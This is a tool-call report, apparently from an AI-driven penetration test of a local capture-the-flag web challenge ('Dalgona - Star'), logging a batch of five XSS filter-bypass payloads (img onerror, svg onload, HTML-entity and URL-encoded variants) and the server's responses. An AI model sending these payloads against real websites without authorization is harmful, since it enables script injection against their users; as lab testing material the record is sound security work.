# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: html_entity_bypass_xss
- **Call ID**: 3EL3URuY8VqpYcMN2MRvaFFf5kp

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32787
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=&lt;img src=x onerror=alert('XSS')&gt;
    /page?name=&#60;img src=x onerror=alert('XSS')&#62;
    /page?name=<IMG SRC=x OnErRoR=alert('XSS')>
    /page?name=<svg/onload=alert('XSS')>
    /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] /page?name=<IMG SRC=x OnErRoR=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [1/5] /page?name=&lt;img src=x onerror=alert('XSS')&gt; -> Status: 0, Size: 0 bytes
[info] [5/5] /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [2/5] /page?name=&#60;img src=x onerror=alert('XSS')&#62; -> Status: 200, Size: 918 bytes
[info] [4/5] /page?name=<svg/onload=alert('XSS')> -> Status: 200, Size: 918 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #3: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-678874384.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=<IMG SRC=x OnErRoR=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;IMG SRC=x OnErRoR=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;IMG SRC=x OnErRoR=alert('XSS')&gt; HTTP/1.1").
                                                                                     ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #1 ---
Path: /page?name=&lt;img src=x onerror=alert('XSS')&gt;
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&amp;lt;img src=x onerror=alert('XSS')&amp;gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&amp;lt;img src=x onerror=alert('XSS')&amp;gt; HTTP/1.1").
                                                                                         ^~~~                     
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #5 ---
Path: /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:53:57 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=&#60;img src=x onerror=alert('XSS')&#62;
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:53:57 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=<svg/onload=alert('XSS')>
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:53:57 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=<IMG SRC=x OnErRoR=alert('XSS')>        0        0         
[info] 1      /page?name=&lt;img src=x onerror=alert('XSS')...   0        0         
[info] 5      /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%2...   200      918       
[info] 2      /page?name=&#60;img src=x onerror=alert('XSS'...   200      918       
[info] 4      /page?name=<svg/onload=alert('XSS')>               200      918       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
